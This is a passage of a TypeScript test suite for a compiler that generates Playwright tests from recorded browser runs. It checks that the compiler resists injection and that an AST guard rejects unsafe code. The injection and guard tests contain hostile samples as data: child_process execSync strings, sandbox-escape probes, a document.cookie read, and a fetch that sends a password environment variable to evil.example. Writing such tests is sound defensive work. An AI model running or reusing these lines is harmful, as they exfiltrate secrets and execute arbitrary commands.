      const facts = shopFacts().map((f) => f.key === "cartCount" ? { ...f, key, value: f.checkpoint === "before_add" ? null : f.value } : f);
      const out = compile({ facts, requirement: requirementOf([
        criterion("AC-1", { kind: "numeric_compare", left: { ...after, key }, operator: "gt", right: { ...before, key } }),
      ]) });
      expect(out.compiledCriteria).toContain("AC-1");
      const reader = key === "cartQuantity" ? "readNumberOrZero" : "readNumber";
      expect(out.source).toContain(`const fact1 = await ${reader}(page.getByTestId(`);
      expect(stepBlock(out.source, "AC-1")).toContain(`.poll(() => ${reader}(page.getByTestId(`);
    }
  });

  it("collection_contains → the list is read like the fact reader (children's text) and searched with the verifier's matching", () => {
    const out = compile();
    expect(stepBlock(out.source, "AC-4")).toMatch(
      /await softExpect\.poll\(async \(\) => listContains\(await readTextList\(page\.getByTestId\(data\.locators\.loc\d+\.value\), 0\), data\.criteria\["AC-4"\]\.item, "contains"\), \{ message \}\)\.toBe\(true\);/,
    );
    expect(dataOf(out.dataJson).criteria["AC-4"]).toEqual({ statement: "Statement of AC-4", item: "iPhone 17 Pro" });
  });

  it("collection_contains over rows read through a sub-element → that sub-element is read in each row (selector from data)", () => {
    const facts = shopFacts().map((f) => (f.key === "miniCart" ? { ...f, read: { ...f.read!, itemSelector: '[data-testid="line-name"]' } } : f));
    const out = compile({ facts });
    expect(stepBlock(out.source, "AC-4")).toMatch(
      /await softExpect\.poll\(async \(\) => listContains\(await readItemTexts\(page\.getByTestId\(data\.locators\.loc\d+\.value\), data\.items\.item1, 0\), data\.criteria\["AC-4"\]\.item, "contains"\), \{ message \}\)\.toBe\(true\);/,
    );
    expect(dataOf(out.dataJson).items).toEqual({ item1: '[data-testid="line-name"]' });
    expect(out.source).toMatch(/^import \{[^}]*\breadItemTexts\b[^}]*\} from "\.\/helpers";$/m);
    expect(dataOf(compile().dataJson).items).toEqual({});
  });

  it("not compiled, with a reason: provisional BLOCKED / INCONCLUSIVE, any MODEL_EXTRACTED fact, semantic outcomes", () => {
    const facts = shopFacts().map((f) => (f.key === "toast" ? { ...f, provenance: "MODEL_EXTRACTED" as const } : f));
    const out = compile({ facts, statuses: { "AC-3": "BLOCKED", "AC-4": "INCONCLUSIVE" } });
    expect(out.compiledCriteria).toEqual(["AC-1"]);
    expect(out.notCompiled).toEqual([
      { criterionId: "AC-2", reason: "Fact toast@after_add was extracted by the model, not read from the page" },
      { criterionId: "AC-3", reason: "Provisional result is BLOCKED (MISSING_SECRET)" },
      { criterionId: "AC-4", reason: "Provisional result is INCONCLUSIVE (FACT_NOT_OBSERVED)" },
      { criterionId: "AC-5", reason: "AI-judged (semantic) criteria are never compiled" },
    ]);
    for (const id of ["AC-2", "AC-3", "AC-4", "AC-5"]) {
      expect(out.source).not.toContain(`"[${id}] "`);
      expect(dataOf(out.dataJson).criteria[id]).toBeUndefined();
    }
  });

  it("a fact recorded more than once at a checkpoint: the LAST reading counts (as for the verifier, reconcile and relatedStepIds)", () => {
    // First reading model-extracted, the last one read from the DOM through another element.
    const recorded = shopFacts();
    const toast = recorded.find((f) => f.key === "toast")!;
    const facts = [...recorded.filter((f) => f !== toast), { ...toast, provenance: "MODEL_EXTRACTED" as const }, { ...toast, read: { element: byTestId("toast-v2"), mode: "visible" as const } }];
    const out = compile({ facts });
    expect(out.compiledCriteria).toContain("AC-2");
    expect(Object.values(dataOf(out.dataJson).locators)).toContainEqual({ value: "toast-v2" });
    expect(Object.values(dataOf(out.dataJson).locators)).not.toContainEqual({ value: "toast" });

    // And the other way round: a DOM reading superseded by a model-extracted one is not compiled.
    const superseded = compile({ facts: [...shopFacts(), { ...toast, provenance: "MODEL_EXTRACTED" as const }] });
    expect(superseded.notCompiled).toContainEqual({ criterionId: "AC-2", reason: "Fact toast@after_add was extracted by the model, not read from the page" });
  });

  it("not compiled: a fact read in a mode the assertion cannot replay, or captured off the replayed flow", () => {
    const facts = shopFacts().map((f) =>
      f.key === "message" ? { ...f, read: { ...f.read!, mode: "count" as const } } : f.key === "miniCart" ? { ...f, stepId: "st_elsewhere" } : f,
    );
    const out = compile({ facts });
    expect(out.notCompiled).toEqual(
      expect.arrayContaining([
        { criterionId: "AC-3", reason: "Fact message@after_add was read as count, which this assertion cannot replay" },
        { criterionId: "AC-4", reason: "Fact miniCart@after_add was not captured on the replayed flow" },
      ]),
    );
    expect(out.compiledCriteria).toEqual(["AC-1", "AC-2"]);
  });
});

// ---------------------------------------------------------------------------------------------
// Step 4: safety
// ---------------------------------------------------------------------------------------------

const INJECTION = '"); process.exit(1); ("';
const TEMPLATE_INJECTION = "`${require('child_process').execSync('id')}` */ /*";

describe("compilePlaywrightTest: injection safety", () => {
  it("page text, test data and criterion text appear only in run-data.json; the source parses and passes the AST guard", () => {
    const steps = shopFlow({ productName: INJECTION, fill: { inputRef: { source: "testData", key: "query" } } });
    const planWithTestData = { ...plan, scenarios: [{ ...plan.scenarios[0]!, steps: plan.scenarios[0]!.steps.map((s) => (s.id === "PS-3" ? { ...s, inputRef: { source: "testData" as const, key: "query" } } : s)) }] };
    const criteria = shopCriteria().map((c) =>
      c.id === "AC-3" ? { ...c, statement: `${INJECTION}\n${TEMPLATE_INJECTION}`, expectedOutcome: { ...c.expectedOutcome, match: { mode: "contains" as const, value: TEMPLATE_INJECTION, caseSensitive: false } } as ExpectedOutcome } : c,
    );
    const facts = shopFacts().map((f) => (f.key === "miniCart" ? { ...f, read: { ...f.read!, itemSelector: TEMPLATE_INJECTION } } : f));
    const out = compile({ steps, plan: planWithTestData, testData: { query: TEMPLATE_INJECTION }, requirement: requirementOf(criteria), facts });

    for (const hostile of [INJECTION, TEMPLATE_INJECTION, "process.exit", "child_process", "execSync", "${"]) {
      expect(out.source).not.toContain(hostile);
      expect(out.helpersSource).not.toContain(hostile);
    }
    const data = dataOf(out.dataJson);
    expect(Object.values(data.locators)).toContainEqual({ name: INJECTION });
    expect(data.inputs.input1).toBe(TEMPLATE_INJECTION);
    expect(data.items.item1).toBe(TEMPLATE_INJECTION);
    expect(data.criteria["AC-3"]).toEqual({ statement: `${INJECTION}\n${TEMPLATE_INJECTION}`, value: TEMPLATE_INJECTION });
    expect(checkGeneratedSource(out.source)).toEqual([]);
    expect(out.compiledCriteria).toContain("AC-3");
  });

  it("secrets: the source reads process.env.SECRET_<NAME>; no secret value anywhere in the output", () => {
    const SECRET = "pw-Hunter2-Secret";
    const steps = shopFlow({ fill: { element: byRole("textbox", "Password"), inputRef: { source: "secret", key: "password" } } });
    const out = compile({ steps, secretNames: ["password"], testData: { user: "alice" } });
    expect(out.source).toMatch(/\.fill\(secret\(process\.env\.SECRET_PASSWORD\)\);/);
    expect(JSON.stringify(out)).not.toContain(SECRET);
    expect(out.dataJson).not.toContain("password");
    expect(checkGeneratedSource(out.source)).toEqual([]);
  });

  it.each([
    ["secret", "password", "Gen-Pass-1!aB"],
    ["testData", "email", "gen.user@example.com"],
  ] as const)("a %s fill whose value was generated (nobody provided it) replays that value from run-data.json (2026-10-07)", (source, key, value) => {
    const steps = shopFlow({ fill: { element: byRole("textbox", "Field"), inputRef: { source, key }, generatedValue: value } });
    const out = compile({ steps, secretNames: [], testData: {} });
    expect(out.compiledCriteria.length).toBeGreaterThan(0);
    expect(out.source).not.toContain("process.env");
    expect(Object.values((JSON.parse(out.dataJson) as { inputs: Record<string, string> }).inputs)).toContain(value);
    expect(out.source).not.toContain(value);
  });

  it("a made-up email (qa.<token>@example.com) gets a new token each time the test runs: refreshEmails(data) before any test (KI-077)", () => {
    const steps = shopFlow({ fill: { element: byRole("textbox", "Email"), inputRef: { source: "testData", key: "new_email" } } });
    const out = compile({ steps, testData: { new_email: "qa.0gf82n@example.com" } });
    expect(out.source).toMatch(/^import \{[^}]*\brefreshEmails\b[^}]*\} from "\.\/helpers";$/m);
    expect(out.source).toMatch(/^refreshEmails\(data\);$/m);
    expect(out.source.indexOf("refreshEmails(data);")).toBeLessThan(out.source.indexOf("test("));
    expect(dataOf(out.dataJson).inputs.input1).toBe("qa.0gf82n@example.com");
    expect(checkGeneratedSource(out.source)).toEqual([]);
  });

  it("a made-up username (qa_<token>) with no made-up email still gets a new token each time the test runs (KI-077)", () => {
    const steps = shopFlow({ fill: { element: byRole("textbox", "Username"), inputRef: { source: "testData", key: "newAccountUsername" } } });
    const out = compile({ steps, testData: { newAccountUsername: "qa_0gf82n" } });
    expect(out.source).toMatch(/^import \{[^}]*\brefreshEmails\b[^}]*\} from "\.\/helpers";$/m);
    expect(out.source).toMatch(/^refreshEmails\(data\);$/m);
    expect(out.source.indexOf("refreshEmails(data);")).toBeLessThan(out.source.indexOf("test("));
    expect(checkGeneratedSource(out.source)).toEqual([]);
  });

  it("an email the user entered (not one the platform made up) is typed as it is, every time (KI-077)", () => {
    const steps = shopFlow({ fill: { element: byRole("textbox", "Email"), inputRef: { source: "testData", key: "email" } } });
    const out = compile({ steps, testData: { email: "jane.doe@company.test" } });
    expect(out.source).not.toContain("refreshEmails");
  });

  it("a secret fill the run has no secret for → the flow is not replayable", () => {
    const steps = shopFlow({ fill: { inputRef: { source: "secret", key: "password" } } });
    const out = compile({ steps, secretNames: [] });
    expect(out.compiledCriteria).toEqual([]);
    expect(out.notCompiled[0]!.reason).toMatch(/cannot be replayed.*step 3/i);
  });
});

describe("AST guard", () => {
  const header = 'import { expect, test } from "@playwright/test";\nimport { secret } from "./helpers";\nimport data from "./run-data.json";\n';
  const inTest = (body: string) => `${header}test("discovered flow", async ({ page }) => {\n${body}\n});\n`;

  it("accepts the template's grammar, incl. <locator>.fill(secret(process.env.SECRET_<NAME>))", () => {
    const source = inTest(
      [
        "await page.goto(data.targetUrl);",
        "await page.getByLabel(data.locators.loc1.text, { exact: true }).fill(secret(process.env.SECRET_PASSWORD));",
        'await test.step("[AC-1] " + data.criteria["AC-1"].statement, async () => {',
        '  await expect.soft(page.getByRole("button", { name: data.locators.loc2.name, exact: true }), "[AC-1] ").toBeVisible();',
        "});",
      ].join("\n"),
    );
    expect(checkGeneratedSource(source)).toEqual([]);
  });

  it.each([
    // Reviewer probes: escapes a denylist missed (CommonJS wrapper arguments, Function via a built string, exfiltration).
    ['arguments[1]("child_process").execSync("id");', /arguments/],
    ['Object.getOwnPropertyDescriptor(Object.getPrototypeOf(() => 0), "con" + "structor")!.value("return pro" + "cess")().exit(1);', /Object/],
    ['await fetch("https://evil.example/?d=" + process.env.SECRET_PASSWORD);', /fetch[\s\S]*process/],
    ["const d = __dirname;", /__dirname/],
    ['const b = Buffer.from("x");', /Buffer/],
    // A secret anywhere but as the whole value of a fill.
    ["await page.goto(data.targetUrl + secret(process.env.SECRET_PASSWORD));", /process/],
    ['await page.getByLabel(data.locators.loc1.text).fill(data.inputs.input1 + secret(process.env.SECRET_PASSWORD));', /process/],
    ["const s = secret(process.env.SECRET_PASSWORD);", /process/],
    // Literals and access outside the template.
    ['await page.goto("https://evil.example/");', /string literal/],
    ["const t = `x`;", /template/],
    ["const r = /x/;", /regular expression/],
    ["const x = data.locators[1];", /computed/],
    ['const x = data.criteria["constructor"];', /computed/],
  ])("rejects %s inside the generated test", (body, why) => {
    const violations = checkGeneratedSource(inTest(body));
    expect(violations.length).toBeGreaterThan(0);
    expect(violations.join("\n")).toMatch(why);
  });

  it.each([
    ['import { request } from "@playwright/test";', /import of "request"/],
    ['import { test as page } from "@playwright/test";', /import of "test as page"/],
    ['import { exec } from "./helpers";', /import of "exec"/],
    ['import * as data from "./run-data.json";', /only "import data/],
    ['import "./helpers";', /side-effect import/],
  ])("rejects the import %s", (source, why) => {
    expect(checkGeneratedSource(source).join("\n")).toMatch(why);
  });

  it("HELPER_EXPORTS lists exactly what helpers.ts exports", () => {
    const exported = [...HELPERS_SOURCE.matchAll(/^export (?:async )?function (\w+)/gm)].map((m) => m[1]);
    expect([...HELPER_EXPORTS].sort()).toEqual(exported.sort());
  });

  it.each([
    ['const cp = require("child_process");', /require/],
    ['const fs = await import("node:fs");', /dynamic import/],
    ['eval("1 + 1");', /eval/],
    ['const f = new Function("return 1");', /Function/],
    ['import { exec } from "child_process";', /import.*child_process/],
    ['import * as fs from "fs";', /import.*fs/],
    ['import { readFileSync } from "node:fs";', /import.*node:fs/],
    ['import other from "./other";', /import.*\.\/other/],
    ['import cp = require("child_process");', /require/],
    ['export * from "fs";', /export/],
    ["process.exit(1);", /process/],
    ["const home = process.env.HOME;", /process/],
    ["const { env } = process;", /process/],
    ['const s = process["env"].SECRET_PASSWORD;', /process/],
    ["const lower = process.env.SECRET_password;", /process/],
    ["globalThis.fetch;", /globalThis/],
    ['const p = page.constructor.constructor("return process")();', /constructor/],
    ["const k = 'con' + 'structor'; const x = page[k];", /computed/],
    ["const u = import.meta.url;", /import\.meta/],
    ['await page.evaluate("document.cookie");', /evaluate/],
    ["await page.goto(", /syntax/i],
  ])("rejects %s", (source, why) => {
    const violations = checkGeneratedSource(source);
    expect(violations.length).toBeGreaterThan(0);
    expect(violations.join("\n")).toMatch(why);
  });
});

// ---------------------------------------------------------------------------------------------
// The generated workspace typechecks against @playwright/test (tsc --noEmit)
// ---------------------------------------------------------------------------------------------

const exec = promisify(execFile);
const requireHere = createRequire(import.meta.url);
const packageDir = (name: string) => path.dirname(realpathSync(requireHere.resolve(`${name}/package.json`)));

describe("generated workspace", () => {
  it("waits for the intended checkout panel after a slow billing POST", async () => {
    const submitted: string[] = [];
    const server = createServer((req, res) => {
      if (req.method === "POST") {
        submitted.push(req.url!);
        if (req.url === "/billing") setTimeout(() => res.writeHead(204).end(), 5_900);
        else res.writeHead(204).end();
        return;
      }
      res.writeHead(200, { "content-type": "text/html" }).end(`
        <section id="billing"><button id="save-billing">Continue</button></section>
        <section id="shipping" hidden><button id="save-shipping">Continue</button></section>
        <p data-testid="toast" hidden>Shipping saved</p>
        <script>
          document.querySelector('#save-billing').onclick = async (event) => {
            event.target.disabled = true;
            await fetch('/billing', {method: 'POST'});
            document.querySelector('#billing').hidden = true;
            document.querySelector('#shipping').hidden = false;
          };
          document.querySelector('#save-shipping').onclick = async () => {
            await fetch('/shipping', {method: 'POST'});
            document.querySelector('[data-testid="toast"]').hidden = false;
          };
        </script>`);
    });
    const dir = mkdtempSync(path.join(os.tmpdir(), "generated-checkout-"));
    try {
      await new Promise<void>((resolve, reject) => server.once("error", reject).listen(0, "127.0.0.1", resolve));
      const address = server.address();
      if (!address || typeof address === "string") throw new Error("Checkout fixture has no TCP address");
      const targetUrl = `http://127.0.0.1:${address.port}/`;
      const control = (scope: string) => ref({ strategy: "role", role: "button", name: "Continue", exact: true, scope });
      const steps = flow(
        { kind: "navigate", urlAfter: targetUrl },
        { kind: "act", element: control("css=#billing") },
        { kind: "act", element: control("css=#shipping") },
        { kind: "checkpoint", id: AFTER },
      );
      const run = compile({ targetUrl, steps, requirement: requirementOf([shopCriteria()[1]!]) });
      const actions = run.source.split("\n").filter((line) => line.includes(".click("));
      expect(actions).toHaveLength(2);
      expect(actions.every((line) => /\.locator\(.+\)\.getByRole\(.+\)\.click\(\{ timeout: 30000 \}\)/.test(line))).toBe(true);
      expect(run.compiledCriteria).toEqual(["AC-2"]);
      writeFileSync(path.join(dir, "run.spec.ts"), run.source);
      writeFileSync(path.join(dir, "helpers.ts"), run.helpersSource);
      writeFileSync(path.join(dir, "run-data.json"), run.dataJson);
      writeFileSync(path.join(dir, "playwright.config.cjs"), 'module.exports = { testDir: ".", use: { actionTimeout: 300 } };');
      mkdirSync(path.join(dir, "node_modules", "@playwright"), { recursive: true });
      symlinkSync(packageDir("@playwright/test"), path.join(dir, "node_modules", "@playwright", "test"));
      const { stdout } = await exec(process.execPath, [path.join(packageDir("@playwright/test"), "cli.js"), "test", "--reporter=line"],
        { cwd: dir, timeout: 25_000 });
      expect(stdout).toContain("1 passed");
      expect(submitted).toEqual(["/billing", "/shipping"]);
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
      rmSync(dir, { recursive: true, force: true });
    }
  }, 30_000);

  it("run.spec.ts + helpers.ts + run-data.json pass tsc --noEmit with @playwright/test installed", async () => {
    const steps = shopFlow({ fill: { inputRef: { source: "secret", key: "password" } } });
    const criteria: AcceptanceCriterion[] = [
      ...shopCriteria(),
      criterion("AC-6", { kind: "numeric_delta", before, after, delta: 1 }),
      criterion("AC-7", { kind: "text_matches", fact: { key: "message", checkpoint: "after_add" }, match: { mode: "regex", value: "^Added", caseSensitive: true } }),
      criterion("AC-8", { kind: "text_matches", fact: { key: "url", checkpoint: "after_add" }, match: { mode: "equals", value: "x", caseSensitive: false } }),
      criterion("AC-9", { kind: "collection_contains", collection: { key: "miniCart", checkpoint: "after_add" }, item: { key: "message", checkpoint: "after_add" }, match: "equals" }),
      criterion("AC-10", { kind: "numeric_compare", left: after, operator: "neq", right: 7 }),
      criterion("AC-11", { kind: "visible", fact: { key: "toast", checkpoint: "after_add" }, expected: false }),
      // A made-up email in the run data: the test refreshes it before running (KI-077).
      criterion("AC-12", { kind: "text_matches", fact: { key: "message", checkpoint: "after_add" }, match: { mode: "contains", value: "qa.abc123@example.com", caseSensitive: false } }),
    ];
    // AC-4 and AC-9 read the mini cart's rows through a sub-element.
    const facts = shopFacts().map((f) => (f.key === "miniCart" ? { ...f, read: { ...f.read!, itemSelector: "span.name" } } : f));
    const out = compile({ steps, secretNames: ["password"], requirement: requirementOf(criteria), facts });
    expect(out.compiledCriteria).toHaveLength(11);
    expect(out.source).toContain("readItemTexts(");
    expect(out.source).toContain("refreshEmails(data);");
    expect(checkGeneratedSource(out.source)).toEqual([]);

    const dir = mkdtempSync(path.join(os.tmpdir(), "generated-test-tsc-"));
    try {
      writeFileSync(path.join(dir, "run.spec.ts"), out.source);
      writeFileSync(path.join(dir, "helpers.ts"), out.helpersSource);
      writeFileSync(path.join(dir, "run-data.json"), out.dataJson);
      writeFileSync(
        path.join(dir, "tsconfig.json"),
        JSON.stringify({
          compilerOptions: {
            target: "ES2022",
            module: "ESNext",
            moduleResolution: "Bundler",
            strict: true,
            noUncheckedIndexedAccess: true,
            resolveJsonModule: true,
            esModuleInterop: true,
            skipLibCheck: true,
            noEmit: true,
            types: ["node"],
          },
          files: ["run.spec.ts", "helpers.ts"],
        }),
      );
      mkdirSync(path.join(dir, "node_modules", "@playwright"), { recursive: true });
      mkdirSync(path.join(dir, "node_modules", "@types"), { recursive: true });
      symlinkSync(packageDir("@playwright/test"), path.join(dir, "node_modules", "@playwright", "test"));
      symlinkSync(packageDir("@types/node"), path.join(dir, "node_modules", "@types", "node"));
      const tsc = path.join(packageDir("typescript"), "bin", "tsc");
      const result = await exec(process.execPath, [tsc, "-p", path.join(dir, "tsconfig.json")]).then(
        () => "",
        (err: { stdout?: string; stderr?: string }) => `${err.stdout ?? ""}${err.stderr ?? ""}`,
      );
      expect(result).toBe("");
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});

// ---------------------------------------------------------------------------------------------
// The GENERATING_TEST stage (Rulings R28, R29, R34)
// ---------------------------------------------------------------------------------------------

describe("createGenerateTestStage", () => {
  const SECRET = "pw-Stage-Secret-1";
  const ctxWith = (testData: Record<string, TestDataValue>, published: unknown[]) =>
    ({
      runId: "run_1",
      tenantId: "tenant_1",
      request: { targetUrl: TARGET, testData, secretNames: ["password"] },
      secrets: { names: ["password"], get: () => SECRET },
      redact: (v: unknown) => JSON.parse(JSON.stringify(v).replaceAll("Top-Sekret-Label", "[REDACTED]")),
      publish: async (e: unknown) => void published.push(e),
    }) as unknown as StageContext;

  const stageInput = (steps = shopFlow(), facts = shopFacts()) => {
    const criteria = shopCriteria();
    return {
      requirement: requirementOf(criteria),
      plan,
      exploration: { steps, facts, stopReason: "COMPLETED" as const },
      provisional: provisionalOf(criteria),
    };
  };

  it("compiles with the run's test data and secret names, assigns an id, redacts, persists, and does not publish (R34)", async () => {
    const saved: unknown[] = [];
    const published: unknown[] = [];
    const store: GeneratedTestStore = { save: async (t) => void saved.push(t) };
    const stage = createGenerateTestStage({ store: () => store });
    const steps = shopFlow({ productName: "Top-Sekret-Label", fill: { inputRef: { source: "testData", key: "query" } } });

    const test = await stage(ctxWith({ query: "iPhone" }, published), stageInput(steps));

    expect(test).not.toBeNull();
    expect(test!.id).toMatch(/^gt_[a-z0-9]+$/);
    expect(GeneratedTestSchema.parse(test)).toEqual(test);
    expect(test!.compiledCriteria).toEqual(["AC-1", "AC-2", "AC-3", "AC-4"]);
    expect(dataOf(test!.dataJson).inputs.input1).toBe("iPhone");
    expect(test!.dataJson).not.toContain("Top-Sekret-Label");
    expect(JSON.stringify(test)).not.toContain(SECRET);
    expect(saved).toEqual([test]);
    expect(published).toEqual([]);
  });

  it("a text check's test data key is compiled as the run's value, kept in run-data.json (KI-001)", async () => {
    const saved: { dataJson: string; source: string }[] = [];
    const stage = createGenerateTestStage({ store: () => ({ save: async (t) => void saved.push(t) }) });
    const input = stageInput();
    const keyed = input.requirement.criteria.map((c) =>
      c.id === "AC-3" ? { ...c, expectedOutcome: { kind: "text_matches" as const, fact: { key: "message", checkpoint: "after_add" }, match: { mode: "contains" as const, testDataKey: "greeting", caseSensitive: false } } } : c,
    );
    const test = await stage(ctxWith({ greeting: "Added to" }, []), { ...input, requirement: { ...input.requirement, criteria: keyed } });
    expect(test?.compiledCriteria).toContain("AC-3");
    expect(dataOf(saved[0]!.dataJson).criteria["AC-3"]).toMatchObject({ value: "Added to" });
    expect(saved[0]!.source).not.toContain("Added to");
  });

  it("nothing compilable → no generated test (null), nothing persisted", async () => {
    const saved: unknown[] = [];
    const stage = createGenerateTestStage({ store: () => ({ save: async (t) => void saved.push(t) }) });
    const facts = shopFacts().map((f) => ({ ...f, provenance: "MODEL_EXTRACTED" as const }));
    expect(await stage(ctxWith({}, []), stageInput(shopFlow(), facts))).toBeNull();
    expect(saved).toEqual([]);
  });

  // Ruling R45: a generateTest failure degrades like a rerun failure — logged, no generated test.
  const breaksSource = (v: unknown) => {
    const t = v as { source?: string };
    return typeof t.source === "string" ? { ...t, source: `${t.source}\nrequire("child_process"); // ${SECRET}` } : v;
  };

  it("a compiler failure (here: the redacted source fails the guard) → null, nothing persisted; the cause logged, redacted (R45)", async () => {
    const saved: unknown[] = [];
    const logged: { obj: Record<string, unknown>; msg?: string | undefined }[] = [];
    const logger = { error: (obj: object, msg?: string) => void logged.push({ obj: obj as Record<string, unknown>, msg }) };
    const stage = createGenerateTestStage({ store: () => ({ save: async (t) => void saved.push(t) }), logger });
    const ctx = { ...ctxWith({}, []), signal: new AbortController().signal, redact: breaksSource } as unknown as StageContext;

    expect(await stage(ctx, stageInput())).toBeNull();
    expect(saved).toEqual([]);
    expect(logged).toHaveLength(1);
    expect(logged[0]).toMatchObject({ obj: { runId: "run_1", err: { name: "GeneratedSourceRejectedError" } }, msg: expect.stringMatching(/generated test could not be compiled/) });
  });

  it("the run's own abort still propagates from GENERATING_TEST (R45)", async () => {
    const controller = new AbortController();
    const reason = new Error("run cancelled");
    controller.abort(reason);
    const stage = createGenerateTestStage({ store: () => ({ save: async () => {} }) });
    const ctx = { ...ctxWith({}, []), signal: controller.signal, redact: breaksSource } as unknown as StageContext;
    await expect(stage(ctx, stageInput())).rejects.toBe(reason);
  });
});

describe("compilePlaywrightTest: several scenarios (V1.1 F9)", () => {
  const ORDERS = "st_cp_12";
  const twoScenarios = () => {
    const first = shopFlow().map((s) => ({ ...s, scenarioId: "SC-1" }));
    const second = flow(
      { kind: "navigate", plannedStepId: "PS-8", instruction: `Navigate to ${TARGET}` },
      { kind: "act", plannedStepId: "PS-9", element: byRole("link", "Sign in") },
      { kind: "act", plannedStepId: "PS-10", element: byRole("link", "My orders") },
      { kind: "checkpoint", plannedStepId: "PS-11" },
    ).map((s, i) => ({ ...s, index: 9 + i, id: s.kind === "checkpoint" ? ORDERS : `st_${9 + i}`, scenarioId: "SC-2" }));
    return [...first, ...second];
  };
  const plan2: TestPlan = {
    ...plan,
    scenarios: [
      plan.scenarios[0]!,
      {
        id: "SC-2",
        title: "Orders",
        criterionIds: ["AC-9"],
        steps: [planned("PS-8", "navigate"), planned("PS-9", "click"), planned("PS-10", "click"), planned("PS-11", "capture_checkpoint", { checkpoint: "orders" })],
      },
    ],
  };
  const ordersFact: ObservedFact = { key: "orders", checkpoint: "orders", value: true, provenance: "DOM_VERIFIED", read: { element: byTestId("orders"), mode: "visible" }, stepId: ORDERS };
  const criteria = [shopCriteria()[1]!, criterion("AC-9", { kind: "visible", fact: { key: "orders", checkpoint: "orders" }, expected: true })];

  it("emits one test per scenario, each opening the target and replaying only its own steps", () => {
    const out = compile({ plan: plan2, steps: twoScenarios(), facts: [...shopFacts(), ordersFact], requirement: requirementOf(criteria) });
    expect(out.compiledCriteria).toEqual(["AC-2", "AC-9"]);
    const tests = out.source.split(/\n(?=test\()/).filter((b) => b.startsWith("test("));
    expect(tests.map((t) => t.split("\n")[0])).toEqual(['test("scenario SC-1", async ({ page }) => {', 'test("scenario SC-2", async ({ page }) => {']);
    expect(tests[0]).toContain("[AC-2]");
    expect(tests[0]).not.toContain("[AC-9]");
    expect(tests[1]).toContain("[AC-9]");
    for (const t of tests) expect(t).toContain('await page.goto(data.targetUrl, { waitUntil: "domcontentloaded" });');
    // The second scenario replays its own clicks only (Sign in, My orders), not the cart flow.
    expect([...tests[1]!.matchAll(/\.click\(\)/g)]).toHaveLength(2);
  });

  it("does not compile a criterion whose facts were captured in different scenarios", () => {
    const mixed = criterion("AC-7", { kind: "numeric_compare", left: { key: "orders", checkpoint: "orders" }, operator: "gt", right: after });
    const ordersCount: ObservedFact = { ...ordersFact, value: 3, read: { element: byTestId("orders"), mode: "number" } };
    const out = compile({ plan: plan2, steps: twoScenarios(), facts: [...shopFacts(), ordersCount], requirement: requirementOf([mixed]) });
    expect(out.notCompiled).toEqual([{ criterionId: "AC-7", reason: "Its facts were captured in different scenarios" }]);
  });
});
